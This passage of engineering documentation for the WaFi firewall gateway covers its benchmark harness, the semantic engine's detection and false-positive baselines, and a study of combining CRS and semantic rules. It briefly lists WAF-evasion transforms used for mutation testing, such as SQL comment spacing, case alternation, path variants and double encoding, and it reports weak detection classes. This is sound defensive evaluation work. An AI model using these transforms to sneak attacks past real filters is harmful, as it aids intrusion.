python3 scripts/eval/lib/report.py <run>    # the scorecard again

scripts/eval/parallel.sh                    # every scenario but the soak, a rig job each, on two rigs at once
NRIGS=1 scripts/eval/parallel.sh h2spec tls # some scenarios on one rig
DRY=1 NRIGS=4 scripts/eval/parallel.sh      # print the schedule only, no job started
DRY=1 NRIGS=4 DRY_ACTUAL=<run> scripts/eval/parallel.sh   # ... with a past run's real minutes
python3 scripts/eval/lib/report.py <run> --compare <older run>   # <run>/compare-<older>.md: what changed beyond the rigs' noise
```

`all.sh`'s default list is every scenario whose script is in
`scripts/eval/`, except the soak (O4), the comparators (WAFs without the
CRS), the HTTP Garden (C7), the prompt-injection sets (L3) and the
classifier (L2): those are asked for by name (`all.sh soak`, `all.sh
comparators`, `all.sh garden`, `all.sh guardsets`, `all.sh classifier`).
The scenarios the proxy kit measures (E1, P8, R1, R3) run with
`scripts/perf/proxies/` (benchmarks/proxy-cases.md). The LLM scenarios
need the `wafi-mock-llm` binary (`MOCK`); the classifier also needs
wafi-classifier's `latency` example (`CLASSIFIER_LAT`, built with `cargo
build --release -p wafi-classifier --example latency`), and the
prompt-injection sets the texts `guardsets_prep.py` makes (`GUARD_SETS`).

### Smoke mode (`SMOKE=1`)

A full run takes hours, so the scripts are otherwise exercised only in
campaigns, and a moved file or a changed external tool breaks them
unnoticed. `SMOKE=1` runs every scenario — those asked for by name
included — with the smallest durations and counts that still go through
all of its steps, to prove the scripts work. It is the "campaign" test
layer's quick check, run by hand as one rig job.

```mermaid
flowchart LR
  job["machine run --class rig --env SMOKE=1"] --> run["all.sh<br/>(or SMOKE=1 parallel.sh)"]
  run --> scen["each scenario: lib/env.sh sets its knobs<br/>to the smoke values, unless already set"]
  scen --> out["OUT smoke-date: status.jsonl,<br/>results, scorecard.md marked as a smoke run"]
  out --> fetch["machine fetch: the results; the rig deleted"]
```

- **Engines.** Two of each kind: `wafi`, `nginx`, `wafi-waf`, `nginx-waf`
  (`PLAIN` and `WAF` override them). Scenarios with their own engine lists
  (WebSocket's variants, h3spec's HTTP/3 engines) keep them.
- **Knobs.** `scripts/eval/lib/env.sh` holds one table, by script, of the
  smoke values: a few seconds per measurement (`SECS`), two points of each
  SLO ladder (`POINTS`), 1,000 connections for P5, the backend in trouble
  for 4 s, two of the exhaustion attacks and 200 slow connections,
  paranoia level 4 only, a one-minute soak on wafi only, 10 BlazeHTTP
  samples of each kind (`BLAZE_SAMPLE`), the first GoTestWAF test case of
  each set (`GTW_CASES`), 40 requests of each attack set (`SET_LINES`),
  the SQL injection and false-positive payloads of waf-bypass, two
  mutation seeds, smuggler's default set, two Autobahn cases
  (`AUTOBAHN_CASES`), 20 HTTP Garden iterations on two origins and two
  proxies, 10 LLM streams, one reference classifier and no garak for L3. A
  variable set on the command line wins over its smoke value.
- **Output.** Results go to their own run directory (`smoke-<date>`, or
  `parallel-smoke-<time>` for `parallel.sh`), never into a real run's, and
  are written as in a real run, so `status.jsonl` and the scorecard are
  produced the same way. The scorecard says at its top that its numbers
  are not measurements.
- **What it needs.** A rig job, which builds `wafi-gateway` and `MOCK`;
  `CLASSIFIER_LAT` (wafi-classifier's `latency` example); `GUARD_SETS` is optional (without it, four texts of its
  own). External tools are downloaded as in a real run. Docker is
  installed on the client and the backend where scenarios need it, and the
  comparators leave the docker daemon on the proxy, as in a real run.
- **`parallel.sh`.** `SMOKE=1` makes it use one rig (unless `NRIGS` says
  otherwise), calibrate for 3 s and queue every scenario; a rig
  keeps taking scenarios after failed ones (in a real run it stops after
  two in a row), since failures are what a smoke run looks for.
- **The proxy kit.** `scripts/dev/machine run --class rig --env SMOKE=1
  --results proxies -- scripts/perf/proxies/all.sh proxies` does the same
  for the proxy comparison on one rig
  ([scripts/perf/proxies/README.md](../../scripts/perf/proxies/README.md)).
- **How long.** On 2026-12-30, on rig 2 through `parallel.sh`: 33
  scenarios in 51 minutes, all `ok` (the first pass on that rig took 73
  minutes, installing Docker, the HTTP Garden's and the comparators'
  images, the client's Python packages and the classifier's model). The
  proxy kit took 10 minutes. The first pass found the breakages listed
  under [Engine variants](#engine-variants) and a few more in the scripts
  (the client's Python copied from the wrong directory, the HTTP Garden
  failing on its second run on a client).

### Several rigs at once (`parallel.sh`)

```mermaid
sequenceDiagram
  participant P as parallel.sh (development machine)
  participant M as scripts/dev/machine
  participant R as each worker's rig
  loop until the queue is empty, per worker
    P->>M: submit all.sh <next scenario>, label eval-rig n, --no-down
    M->>R: the job (the first sets the rig up and calibrates)
    R->>P: log followed, results fetched into OUT/rig n
  end
  P->>P: merge every rig's files, write scorecard.md
```

- **Rigs.** `NRIGS` workers (2, the `rig` class's maximum in
  `infra/machines.toml`), each with a label of its own, so that its jobs
  land on one rig, kept up between them (`--no-down`; it deletes itself a
  few minutes after the last). Interrupting `parallel.sh` cancels the jobs
  running.
- **Readiness.** A rig's first job builds the tree's binaries, installs
  them and the scripts (`setup.sh`, again only when the binary or a script
  changed) and runs the calibration (nginx, HTTP/1.1, GET /1k).
- **The queue.** The scenarios go on one queue, longest first. Each rig
  takes the next one whenever it finishes one (a job, `all.sh <scenario>`,
  its results fetched into `$OUT/rig<n>`), so a scenario that runs long
  holds up only its own rig. A scenario runs all its engines on one rig. A
  worker whose job could not run puts the scenario back and takes no more;
  one with two failed scenarios in a row takes no more. `$OUT/.queue` then
  holds the scenarios no rig took.
- **Output.** At the end it merges the rigs' files into `$OUT` and writes
  one scorecard. `groups.json` names the rig each scenario ran on,
  `durations.jsonl` records each scenario's rig, start, end and minutes,
  `calib.jsonl` the calibrations, and the scorecard's "Rigs" section lists
  each rig's CPU, calibration and scenarios.
- **Ordering.** The built-in `DURATIONS` (minutes per scenario) only order
  the queue; `DURATIONS_FROM=<run>` orders it by an earlier run's minutes,
  and the run prints its own in the table's syntax.
- **Dry runs.** `DRY=1` starts no job: it prints the queue's schedule on
  `NRIGS` (or `RIGS`) rigs and, for comparison, the fixed groups
  parallel.sh used before 2026-12-29, each against the lower bound (the
  longest scenario, or the rig-minutes shared evenly). `DRY_ACTUAL=<run or
  durations.jsonl>` gives the scenarios other minutes than the schedule
  was made from, as a run that does not go to plan.

### Run status

`all.sh` records each scenario in `$OUT/status.jsonl`: `ok` (exit 0,
results written), `partial` (a non-zero exit, but results written: they
are in the scorecard, and the log says what failed) or `failed` (no
results). The run exits non-zero only when a scenario failed. The rig is
deleted when the job ends.

### The scorecard

`scripts/eval/lib/report.py` writes one page:
- each axis's table, with the winner of each row marked;
- a per-axis summary: wins, ties within 5% (`--tie`), losses;
- the raw-output path of every number;
- under each table, the traffic it measured and, for WAF tables, the rule
  set: "realistic mix" (the seeded production mix) or "repeated identical
  request" (wrk repeating one request, which favours caches such as the
  WAF's verdict cache). Read a repeated-request number only next to the
  realistic-mix one.

Nothing is averaged across axes: a WAF that is fast because it inspects
less shows up in the efficacy tables beside its speed.
`scripts/eval/lib/charts.py` draws charts of one run against another
(`docs/benchmarks/charts/eval-20261229/` holds the 2026-12-29 run's).

### Comparing two runs

`report.py <run> --compare <older run>` writes
`<run>/compare-<older run's name>.md`. It lists every WaFi row of both
runs: the rig each ran on, the old and new value, the change and a
verdict. Throughput and CPU rows are also normalised, against nginx in the
same row (same rig, same scenario) or else against the calibration of the
rig each run's scenario ran on.

A change counts only beyond the noise: for measured rows (rates,
latencies, CPU, memory, time) the largest spread of one run's
calibrations (19% for the runs of 2026-12-28 and 2026-12-29; `--noise`
overrides it), for counts (detections, cases, findings) 5% (`--tie`).
Changes beyond the noise get one of these verdicts:
- **WaFi**: WaFi changed;
- **lone**: worse, but the only such row of its scenario. Confirm it with
  an A/B on one rig before acting on it;
- **rig**: another engine in the row moved the same way, at least 9/10 as
  much;
- **step**: within one step of the SLO ladder (the rate sweep steps by 25%);
- **noise**: within what the reference path itself moved (L1: straight to
  the mock);
- **saturated**: a tail or a CPU reading taken with the proxy's CPU 90% busy.

On 2026-12-29 against 2026-12-28 it reached the conclusions reached by hand
in [benchmarks/proxy-results.md](proxy-results.md):
- the SLO capacities (HTTP/1.1 and HTTP/2) moved by one ladder step that
  HAProxy took too;
- the CPU per handshake at 64 clients (P4) is a lone reading (the A/B did
  not reproduce it);
- L1's 100-stream TTFT and 1,000-stream gap are noise;
- P5's memory, O3, O1, C6 and R5 changed because WaFi changed.

A lone row can also be the price of a change in another row: R5's
flapping-upstream p99 rose because those requests now wait instead of
failing.

### Lessons from earlier runs

- **A single run's outlier is not a regression.** Two rows of the
  2026-12-29 run that looked like regressions did not reproduce in an A/B
  on one rig (alternating the binaries, two rounds each): CPU per
  handshake at 64 clients (595 µs in the run; 400–412 µs before and after
  in the A/B) and L1 stream tails. `report.py --compare` marks such rows
  as `lone`.
- **WebSocket with the WAF blocking.** Once WaFi agreed permessage-deflate,
  Autobahn's compression cases (12.\*, 13.\*) carry a JSON and an HTML file
  as text messages, which the CRS refuses (close code 1008): false
  positives. Each such case then waits out Autobahn's timeout, and the
  scenario took about 2 hours instead of 75 minutes. Those cases now run
  only in `wafi-wsid` (detect mode); `websocket.sh` leaves them out for
  `wafi-wsi` and `wafi-wsil`.
- **Deal scenarios from a queue, not in fixed groups.** `parallel.sh`
  used to deal the scenarios out once, as fixed groups: rigs that finished
  early stood idle while one rig still had five scenarios queued behind the
  2-hour WebSocket run, and the run had to be finished by hand. With the
  queue, `DRY=1` replays that run's minutes on four rigs in 112 minutes
  (the WebSocket run's own length) instead of 143.
- **Orphaned scripts spoil results.** On 2026-12-28 scenario scripts of an
  interrupted run kept switching engines on other rigs for two hours; the
  affected results were discarded and rerun (docs/development/engineering-lessons.md
  §3).

## Semantic engine evaluation

The semantic engine (docs/waf/semantic-engine.md) and the API security
engine (docs/security/api-contract.md) are measured on wafi-datasets'
splits. One command checks the slices against `02_splits/manifest.json`,
runs the engine and the shipped rule file on them, and prints the report:

```bash
export WAFI_DATASETS_DIR=<wafi-datasets artifacts>
scripts/waf/semantic-eval.sh --slices attacks_in_scope,benign_hard,benign_full   # val: the baseline
scripts/waf/semantic-eval.sh --splits train        # diagnosing misses on train (not a baseline)
scripts/waf/semantic-eval.sh --holdout "v2.6 release numbers"   # adds locked_holdout: see the holdout rule
```

It runs two measurements on the same slices:

- **The engine** (`semantic_eval`, an example of `wafi-modsec`) on the
  evaluator's own field extraction: `wafi-inspect`'s parser takes the path,
  query, body arguments, cookies, User-Agent, Referer and custom `X-*`
  headers and the raw body (a JSON body sent as `text/plain` or without a
  Content-Type is parsed as JSON). The raw-body check of a parsed body runs
  exactly the languages of rule 210003, read from the rule file.
- **The shipped rule file** (`semantic.conf`) through `wafi-modsec`
  (`semantic_ab.py`, sets `ds-<split>-<slice>`). It inspects every header,
  and a body as wafi-modsec's body processors parse it, so its numbers
  differ from the engine's. **Quote the rule file's row for what a
  deployment sees.** On the retired Dev slices (2026-12-29) the two agreed
  on attacks, but the rule file refused two to three times as many benign
  requests (telemetry beacons sent as `text/plain` or without a
  Content-Type, which wafi-modsec parsed as forms). Since wafi-modsec reads
  one JSON document as JSON there (2026-12-30), the gap is about half that
  (docs/waf/semantic-engine.md, "Reproducing the numbers").

The rule file is also measured on BlazeHTTP, E9 and E10 in-process
(`LOCAL=1 scripts/waf/semantic-ab.sh`), and through the gateway on a rig
(`semantic-ab.sh` without `LOCAL`).

**The report every release gives** (`scripts/waf/semantic_report.py`, from
the JSON reports):
1. the run: date, commit, machine, decoding on or off, the raw-body
   languages, the splits' manifest (build date, split salt, checksum);
2. headline: recall on the attack slice and FPR on each benign slice, at M+
   and H, for the engine, and the rule file's refusals on the same slices;
3. per language, on strict single-language `strong_construct` attacks:
   `n`, recall with a 95% Clopper-Pearson interval, and both averages:
   micro (pooled, dominated by SQL and path) and macro (the unweighted mean
   over languages). Quote the macro average and the intervals of the small
   classes next to the micro one;
4. FPR per benign source with the kind of traffic it is (web browsing,
   application traffic, production log): a rate on browsing traffic says
   little about developer content, query-DSL APIs or CMS editors;
5. the whole-request verdict (`detect_request`, which assembles repeated
   parameters and promotes findings across fields) against the per-field
   verdict, per tier and step, with the time each path takes;
6. mutation retention.

**Mutation retention** is a per-release metric: of the attack requests
detected before a transform, the share still detected after it. The
mutation set is derived from the attack slice by the transforms
`semantic_eval` defines (`Mutation`), each keeping what the attack does:
- `wire` (only the encoding the parser removes changes): every byte of a
  query or form value percent-encoded; values re-encoded with `+` for
  spaces; JSON string punctuation as `\u00XX`;
- `surface` (the arguments move to another place the application reads):
  a body-less request's query as a form body, and as a JSON object;
- `language` (an equivalent payload in its own language): SQL spaces as
  `/**/`, SQL keywords in alternating case, HTML tag names in alternating
  case, `../` as `.././`, shell spaces as tabs;
- `decode` (the application decodes twice): values percent-encoded twice.

A transform that does not apply to a request (no query, not SQL, ...) is
not counted; the report gives how many requests each applies to.
`--mutations-out` writes the set, to run it through other WAFs. It
complements E15, which searches for SQL injection bypasses adaptively.

### Baseline on wafi-datasets (2026-12-30)

The reference numbers of the semantic engine and the API security engine,
on `val` of snapshot `20261230_v2.1`. They replace the first baseline,
measured the same day on the retired v1 split (kept in
[History](#semantic-engine-baseline-on-the-retired-v1-split-2026-12-30)),
and the retired Dev/Holdout figures (in docs/waf/semantic-engine.md and
docs/waf/declarative-engine.md, labelled).

- **Build:** engine and rule file (`crates/wafi-core/waf/semantic.conf`)
  at `9ad67c6`, release build, decoding on.
- **Machine:** 48 threads on a Xeon Platinum 8370C (the build VM). The
  results are counts and do not depend on the machine.
- **Data:** snapshot `20261230_v2.1` (splits built 2026-12-30T10:56:46Z,
  salt `wafi-split-v2`).
- **Run:** `scripts/waf/semantic-eval.sh --slices
  attacks_in_scope,benign_hard,benign_full`. `locked_holdout` and
  `eval_temporal` were not run.

| Slice | `n` | engine M+ / H | rule file refused (M+) |
| --- | ---: | ---: | ---: |
| `attacks_in_scope` (recall) | 30,889 | 86.600% / 79.264% | 88.280% (27,268 of 30,888) |
| `benign_hard` (FPR) | 34,217 | 0.523% / 0.491% | 0.511% (175) |
| `benign_full` (FPR) | 106,525 | 0.344% / 0.227% | 0.383% (408) |

The rule file is measured through `replay_raw`, which leaves out one
attack request (30,888 of 30,889).

**After the shell analyser's fix** (a `(` after a word is no subshell;
[Where the default's false positives on v2.1 came from](#where-the-defaults-false-positives-on-v21-came-from-and-what-was-fixed)),
the same run at `8a74b78`: recall unchanged on every row and language
(86.600% / 79.264%); engine FPR `benign_hard` 0.371% / 0.310% and
`benign_full` 0.263% / 0.137% (M+ / H); the rule file refuses 0.359% (123)
of `benign_hard` and 0.302% (322) of `benign_full`. `wafi_hard_benign` fell
from 59.70% to 27.00% (`benign_full`, M+); without it the engine's FPR is
0.21% and 0.20%, as before.

Attack recall counts every in-scope request, `minimal_probe` ones too
(2,028 requests, 21.40% M+); `strong_construct` alone is 91.18% / 83.50%
M+ / H. Per language, on strict single-language `strong_construct` attacks
(the small classes have wide intervals: `semantic_report.py` prints them):

| Language | `n` | M+ / H recall |
| --- | ---: | ---: |
| `sql` | 14,304 | 98.56% / 91.53% |
| `path` | 6,506 | 71.57% / 59.42% |
| `xss` | 4,519 | 98.03% / 97.68% |
| `shell` | 761 | 82.79% / 80.03% |
| `ssrf` | 337 | 97.33% / 96.44% |
| `lookup` | 112 | 100.00% / 96.43% |
| `code` | 92 | 85.87% / 85.87% |
| `template` | 77 | 88.31% / 57.14% |
| `xml` | 49 | 95.92% / 93.88% |
| `ldap` | 27 | 81.48% / 81.48% |
| `nosql` | 25 | 88.00% / 88.00% |
| `deser` | 22 | 63.64% / 63.64% |
| `xpath` | 12 | 58.33% / 50.00% |
| micro | 26,843 | 91.32% / 84.37% |
| macro (mean of 13) | | 85.37% / 80.12% |

Benign FPR (engine, M+) by source on `benign_full`:
- `openappsec_legit` (web browsing, 94,048 requests): 0.078%;
- `wamm` (application traffic, 11,282): 1.170%, fifteen times browsing's;
- `hf_aiwaf` (synthetic hard benign, 841): 0.119%;
- `crs_regression` (the CRS's own false-positive test cases, 91): 3.30%;
- `wafi_hard_benign` (wafi-datasets' own hard benign requests, 263):
  59.70%. This new source is built to be hard (attack syntax quoted in
  prose, code snippets, encoded values) and accounts for most of the
  refusals on `benign_hard` (108 of 179); without it the engine's FPR is
  0.21% on `benign_hard` and 0.20% on `benign_full`.

Mutation retention on the attacks is 98.92–100% per transform
(`sql_inline_comment` the lowest; 99.963% over all). The whole-request
verdict (`detect_request`) adds 1 / 6 attacks (M+ / H) over the per-field
verdict and no benign request.

**Compared with the v1 baseline.** The engine is the same; the data are
not (a new split salt, so other sites and days in `val`, and three new
sources). Recall is about the same (86.60% against 86.46% M+). FPR rose on
`benign_hard` (0.52% against 0.24%) because of `wafi_hard_benign`; on the
sources both snapshots have, it fell on web browsing (0.078% against
0.120%) and rose on application traffic (1.17% against 0.97%).

### The v0.1.0 release on `locked_holdout` (2026-12-31)

The semantic engine's own numbers for the v0.1.0 release report, taken
once on `locked_holdout` under the [Holdout rule](#holdout-rule):
`scripts/waf/semantic-eval.sh --holdout` from a clean tree at the release
commit (`7c9fc9b`), snapshot `20261230_v2.1` (salt `wafi-split-v2`),
totals only (the use is logged in
[`locked-holdout-uses.log`](locked-holdout-uses.log)). The gateway's
default WAF (the CRS and the semantic rules) on the same split is in the
release's notes: 94.07% of attacks refused, 1.18% of `benign_hard`.

| Split | Slice | n | engine M+ | engine H | rule file (`semantic.conf`) | Metric |
| --- | --- | ---: | ---: | ---: | ---: | --- |
| `locked_holdout` | `attacks_in_scope` | 59,872 | 86.80% | 78.70% | 88.49% | recall |
| `locked_holdout` | `benign_hard` | 64,858 | 0.331% | 0.261% | 0.313% | FPR |
| `val` | `attacks_in_scope` | 30,889 | 86.66% | 79.32% | 88.34% | recall |
| `val` | `benign_hard` | 34,217 | 0.371% | 0.310% | 0.359% | FPR |

Per language (strict single-language `strong_construct`, M+): SQL 97.95%,
XSS 97.35%, shell 81.65%, path 72.34%; micro 90.61% over 52,715 attacks.
Mutation retention over all transforms: 99.98%. These numbers are now
"seen holdout" for any later release.

**API security.** What WaFi's API protection catches of the
`api_security` CVEs, per class of flaw and deployment, is in
[API security: what catches the API CVEs](#api-security-what-catches-the-api-cves-2026-12-30).

### Benign values per source (wafi-datasets v3.4, 2026-12-31)

wafi-datasets v3.x publishes values, not requests: each row is one value
and the place it was taken from. `scripts/waf/value-fp.sh` puts each benign
`val` value of v3.4 (tag `v3.4-r2`; 21,478 values) in that place in a
request (path, query, JSON or form body, header, cookie, raw body; PUT,
PATCH and DELETE as POST) and counts the requests the gateway's default
WAF refuses, on `937cde1a`. These are rates per value in a minimal request,
not the rates of real traffic.

```bash
scripts/dev/machine run --class build --results value-fp -- scripts/waf/value-fp.sh value-fp
```

| Source | What it holds | Values | Refused | Rate | By the semantic rules |
| --- | --- | ---: | ---: | ---: | ---: |
| `openappsec_legit` | web browsing | 5,179 | 7 | 0.14% | 3 |
| `hf_aiwaf` | API requests | 1,470 | 4 | 0.27% | 0 |
| `aya_prompts` | chat prompts, many languages | 833 | 0 | 0.00% | 0 |
| `wamm` | application traffic | 761 | 4 | 0.53% | 0 |
| `openapi_examples` | API descriptions' examples | 517 | 2 | 0.39% | 0 |
| `citation_api_paths` | API paths | 489 | 0 | 0.00% | 0 |
| `graphql_queries` | GraphQL | 221 | 0 | 0.00% | 0 |
| `search_queries` | search terms | 210 | 0 | 0.00% | 0 |
| `http_fixtures` | request bodies from test suites | 347 | 11 | 3.17% | 1 |
| `github_docs` | documentation | 3,340 | 140 | 4.19% | 103 |
| `ghsa_advisories` | security advisories | 2,151 | 136 | 6.32% | 102 |
| `tldr_pages` | command-line examples | 2,014 | 233 | 11.57% | 205 |
| `text_to_sql` | SQL in a parameter | 747 | 96 | 12.85% | 96 |
| `source_code` | code in a parameter | 2,779 | 437 | 15.73% | 358 |
| `database_queries` | database queries | 179 | 31 | 17.32% | 31 |
| `stackexchange_sql` | SQL from questions | 136 | 29 | 21.32% | 29 |
| other (four sources under 100 values) | CRS tests, queries, hard cases, MongoDB | 105 | 12 | 11.43% | 12 |
| **all** | | **21,478** | **1,142** | **5.32%** | **940** |

- Ordinary browsing, API, GraphQL, search and chat values are refused
  rarely (under 0.6%). The refusals are where a parameter holds code,
  shell commands or a database query: the semantic rules refuse them unless
  the field is declared `kind=code` or `querydsl`, which an OpenAPI
  contract's schema can say (`x-wafi-kind`, `contentMediaType`;
  [api-contract.md](../security/api-contract.md)).
- MongoDB queries (6 of 9) are refused as operator injection, for the same
  reason.
- A rare case: a CSP violation report whose `blocked-uri` is a loopback
  address (`wss://127.0.0.1:5901/`) was refused as SSRF; fixed since (rules
  210022-210027, [semantic-engine.md](../waf/semantic-engine.md)).

## Combining the CRS and the semantic rules (2026-12-30)

This section records how the gateway's default WAF policy was chosen: when
both the CRS and the semantic rules are loaded, which of them refuses a
request. The result is `crates/wafi-core/waf/crs-semantic.conf`.

### The question

The CRS and the semantic rules together detect the most, but the benign
requests they refuse are almost all the CRS's. Until this study they
combined as an OR:
- a CRS anomaly score of 5 blocked (at PL1, one critical rule);
- a semantic Medium or High finding blocked (rules 210004/210005);
- an incomplete semantic inspection (a value too large to scan whole)
  added 3 to the CRS's score (rule 210006).

The question was whether a policy, in configuration only, keeps the OR's
detection with the semantic rules' false positives.

### Method

```mermaid
flowchart LR
  slices["val slices<br/>attacks_in_scope, benign_hard, benign_full"] --> dump["combo_dump example<br/>gateway rule set, DetectionOnly"]
  dump --> lines["one line per request:<br/>score each CRS rule added,<br/>semantic findings, body errors"]
  lines --> table["combo.py table<br/>every candidate policy computed offline"]
  table --> pick["default chosen"]
  pick --> verify["combo.py conf: the real rule set,<br/>run again and compared request by request"]
```

- `combo_dump` (`crates/wafi-modsec/examples/combo_dump.rs`) runs each
  request of a slice through the gateway's rule set for a proxy site
  (engine settings, CRS setup, the proxy defaults the tuning restores, CRS
  4.32.0 with `semantic.conf` before the CRS's blocking evaluation,
  REQUEST-949) with `SecRuleEngine DetectionOnly`, so every rule runs. It
  writes what each rule added to the PL1 anomaly score (a rule scores once
  for each value it matches), the semantic findings with their languages
  and tiers, the incomplete inspections and the body errors.
- Every candidate policy is then computed from those lines
  (`scripts/waf/combo.py table`), with the CRS's own method and
  content-type lists.
- The chosen default was run through the real rule set (below). Every
  request it refused carries a semantic finding, a body error or a rule
  that blocks alone, as designed.

Engine at `739779c`, wafi-datasets `20261230_v1.0`, `val` only.
`attacks_in_scope` is 28,727 requests (26,795 `strong_construct`, 1,932
`minimal_probe`), `benign_hard` 31,166, `benign_full` 104,468 (it contains
`benign_hard`). Every policy includes the body-error rules (200002–200004,
200016: a body the parser could not read, or a multipart body backends may
read differently), which refuse whatever the policy.

### The candidates

T is the CRS anomaly threshold. The label in brackets is the one
`combo.py table` prints (it has nothing to do with the protocol scenarios
C1–C8).

| Policy | TPR | `strong_construct` | `minimal_probe` | FPR `benign_hard` | FPR `benign_full` |
| --- | ---: | ---: | ---: | ---: | ---: |
| Semantic rules only (M+) | 88.19% | 93.08% | 20.29% | 0.38% | 0.38% |
| CRS only (PL1, T=5) | 63.47% | 62.78% | 72.93% | 45.18% | 22.96% |
| **OR (before)**: CRS T=5, semantic M+ blocks, incomplete +3 | **96.85%** | **98.09%** | 79.66% | 45.18% | 22.99% |
| Higher CRS threshold, semantic M+ blocks [C1]: T=7 | 93.92% | 96.94% | 52.07% | 11.34% | 5.22% |
| same, T=10 | 90.99% | 95.42% | 29.55% | 8.63% | 4.33% |
| same, T=15 | 89.25% | 93.93% | 24.33% | 4.48% | 2.58% |
| same, T=20 | 88.57% | 93.37% | 22.05% | 3.65% | 2.18% |
| One score, the semantic finding added to the CRS's [C2]: Medium +5, High +10, T=10 | 90.05% | 94.45% | 28.93% | 8.63% | 4.31% |
| same, Medium +10, High +15, T=15 | 88.30% | 92.96% | 23.71% | 4.48% | 2.56% |
| same, Medium +15, High +20, T=20 | 87.62% | 92.40% | 21.43% | 3.65% | 2.16% |
| The CRS families the semantic engine parses (932–934, 941, 942) log only, T=5 [C3a] | 95.20% | 96.87% | 72.00% | 27.27% | 13.27% |
| The content-type and method rules (920420, 911100) log only, T=5 [C3b] | 95.08% | 98.07% | 53.73% | 25.25% | 15.05% |
| C3a's families and the protocol families (911, 920, 921, 943) log only, T=5 [C3c] | 92.88% | 96.60% | 41.25% | 0.58% | 0.53% |
| As C3c, the access-policy rules still blocking alone [C3c′] | 94.70% | 96.66% | 67.55% | 25.13% | 10.76% |
| Agreement: 932–934/941/942 count only with a semantic finding of their class (Low or above, from a run with `@detectSemantic low`) [C4] | 95.22% | 96.89% | 72.05% | 27.27% | 13.27% |
| T=7, the LFI rules (930) block alone [C5] | 95.55% | 97.57% | 67.49% | 11.34% | 5.25% |
| T=7, the LFI rules and the access policy block alone [C6] | 95.82% | 97.58% | 71.33% | 28.98% | 12.63% |

The *access policy* is the set of CRS rules that enforce a site's
configured lists rather than detect attacks: allowed methods (911100),
content types (920420), their charsets (920480), HTTP versions (920430),
restricted file extensions (920440) and restricted headers (920450).

### Where the CRS's false positives come from

Of the 23,622 `benign_full` requests the OR refused on the CRS alone, one
rule made the whole score in 19,577: 920420 (content type not in the
allowed list) 7,925, 932270 5,065, 942550 1,882, 942100 1,552, 921140
1,223, 943110 495, 911100 347. The other 4,045 combine rules. (A rule
matching two values scores twice.)

The CRS-only catches among attacks are a different set:
- the LFI rules (930100/930110/930120/930130): 1,294 attacks the semantic
  rules missed, against 103 benign requests;
- protocol rules: 920250 (UTF-8 abuse) 595, 920420 512, 920270 85;
- the regex rules of the semantic classes: 942100 121, 932130 113, 942160
  79, 932160 74, 941390 66.

So single PL1 regex hits are mostly false positives on ordinary traffic,
LFI hits are mostly attacks, and 920420 is both.

### What each candidate shows

- **Higher threshold** [C1]: a threshold of 7 means no single PL1 rule
  blocks (a critical rule scores 5), and removes three quarters of the
  false positives; beyond 7 the CRS adds little detection.
- **One score** [C2]: the semantic finding has to be worth the threshold,
  so this is the OR with a higher CRS threshold, or less.
- **Families logged only** [C3]: dropping whole families either keeps most
  false positives (C3a: 920420 remains) or loses the CRS's LFI and
  protocol catches with them (C3c reaches the semantic false-positive
  level at 92.88% detection).
- **Agreement** [C4]: the semantic engine reports Low almost never (41
  attacks, 6 benign requests on `val`), so requiring a semantic finding of
  the class is C3a; agreement with a Medium+ finding adds nothing, as that
  finding blocks alone.
- **Threshold 7 with exceptions** [C6]: the LFI rules and the access
  policy still block alone (95.82% at 28.98% / 12.63%); most of what is
  left is the content-type list (below).
- **C3c′** keeps the CRS where it is precise, keeps the access policy, and
  leaves injection to the semantic rules.

### Where the access policy refuses ordinary traffic

920420 alone refused 7,925 `benign_full` requests under the OR: browser
beacons and reports (`navigator.sendBeacon` sends `text/plain`: 9,703 of
the 10,155 920420 hits; `application/csp-report` 196). Under C3c′ with
`text/plain` allowed, the access policy's remaining refusals
(`benign_hard` / `benign_full`) were:
- 920420: 220 / 521 (`application/csp-report` 196, then OHTTP, Chrome UMA,
  protobuf);
- 911100: 58 / 427 (PUT 175, TRACE 164, DELETE 73, PATCH 15);
- 920480: 21 / 103 (every one `charset=utf8` on JSON);
- 920450: 0 / 72 (`X-HTTP-Method-Override` 68, `Content-Encoding` 4);
- 920440: 0 / 19.

Allowing `text/plain` costs the OR 1.6 points of attacks: 469 requests,
460 of them `wamm` probes, `text/plain` POSTs caught by 920420 (429 with an
incomplete inspection), not by what they carry. A `text/plain` body is
still inspected: a body of a type no processor takes is parsed into `ARGS`
(as JSON if it is one JSON document, else as a form;
`SecRequestBodyUnknownArgs`, on by default), and CRS 901340 exposes it as
`REQUEST_BODY`, so the CRS and the semantic rules see it as before.

### The default: layered by confidence

Each class of attack is decided by the engine that is precise for it, as
F5's violation rating or Cloudflare's managed rules beside its OWASP
anomaly score do, rather than one score summing signals of very different
precision:
- **injection** (SQL, XSS, shell, PHP and code, generic) **and protocol
  anomalies**: the semantic rules decide (210004/210005); the CRS's rules
  for them (911, 920, 921, 932–934, 941–943) score and log;
- **CRS classes the semantic engine does not parse**, whose rules match
  fixed names, signatures and structures: scanners (913), header injection
  in a query parameter (921160, since 2027-01-01: on the validation split's
  170,000 benign requests it matched none, and it refuses 10 attacks the
  semantic rules let through), multipart attacks (922100–922130), LFI
  (930), RFI (931), Java (944). They block alone, and since 2026-12-31 so do the rules refusing uploads named as PHP
  scripts or session files (933110, 933111, 933220), for the same reason:
  the semantic engine reads no file names;
- **the access policy** the site's tuning sets (911100, 920420, 920430,
  920440, 920450, 920480) blocks alone: it is configuration, not
  detection.

```mermaid
flowchart TD
  req["Request"] --> sem{"Semantic finding,<br/>Medium or High?"}
  sem -->|"yes: 210004 / 210005"| deny["Refused"]
  sem -->|no| alone{"A CRS rule that blocks alone matched?<br/>913, 921160, 922100-922130, 930, 931, 944,<br/>PHP upload names, or the access policy"}
  alone -->|"yes: 210008 / 210009 raise the score to the threshold"| deny
  alone -->|no| body{"Body unreadable or ambiguous?<br/>200002-200004, 200016"}
  body -->|yes| deny
  body -->|no| log["Passed; the other CRS rules'<br/>anomaly score is logged"]
```

(The rules run by phase, not in this order: the diagram shows which rules
can refuse, not when.)

How the configuration implements it:
- `crates/wafi-core/waf/crs-semantic.conf` sets the CRS's anomaly
  threshold out of reach (10000; rule 210010), unless the CRS setup, the
  policy's `anomaly_threshold` or the gateway's `before_crs` rules set one,
  and marks the rules that block alone;
- rules 210008/210009 in `semantic.conf` raise the score to the threshold
  when one of those matched;
- the proxy sites' default lists are widened with what browsers and APIs
  send as a matter of course (`crates/wafi-core/src/security/waf_tuning.rs`):
  content types `text/plain`, `text/ping` (the HTML standard's hyperlink
  auditing, `<a ping>`; added after the study), `application/csp-report`,
  `application/reports+json`; methods PUT, PATCH, DELETE (TRACE stays
  refused); the charset spelling `utf8`. `X-HTTP-Method-Override` stays
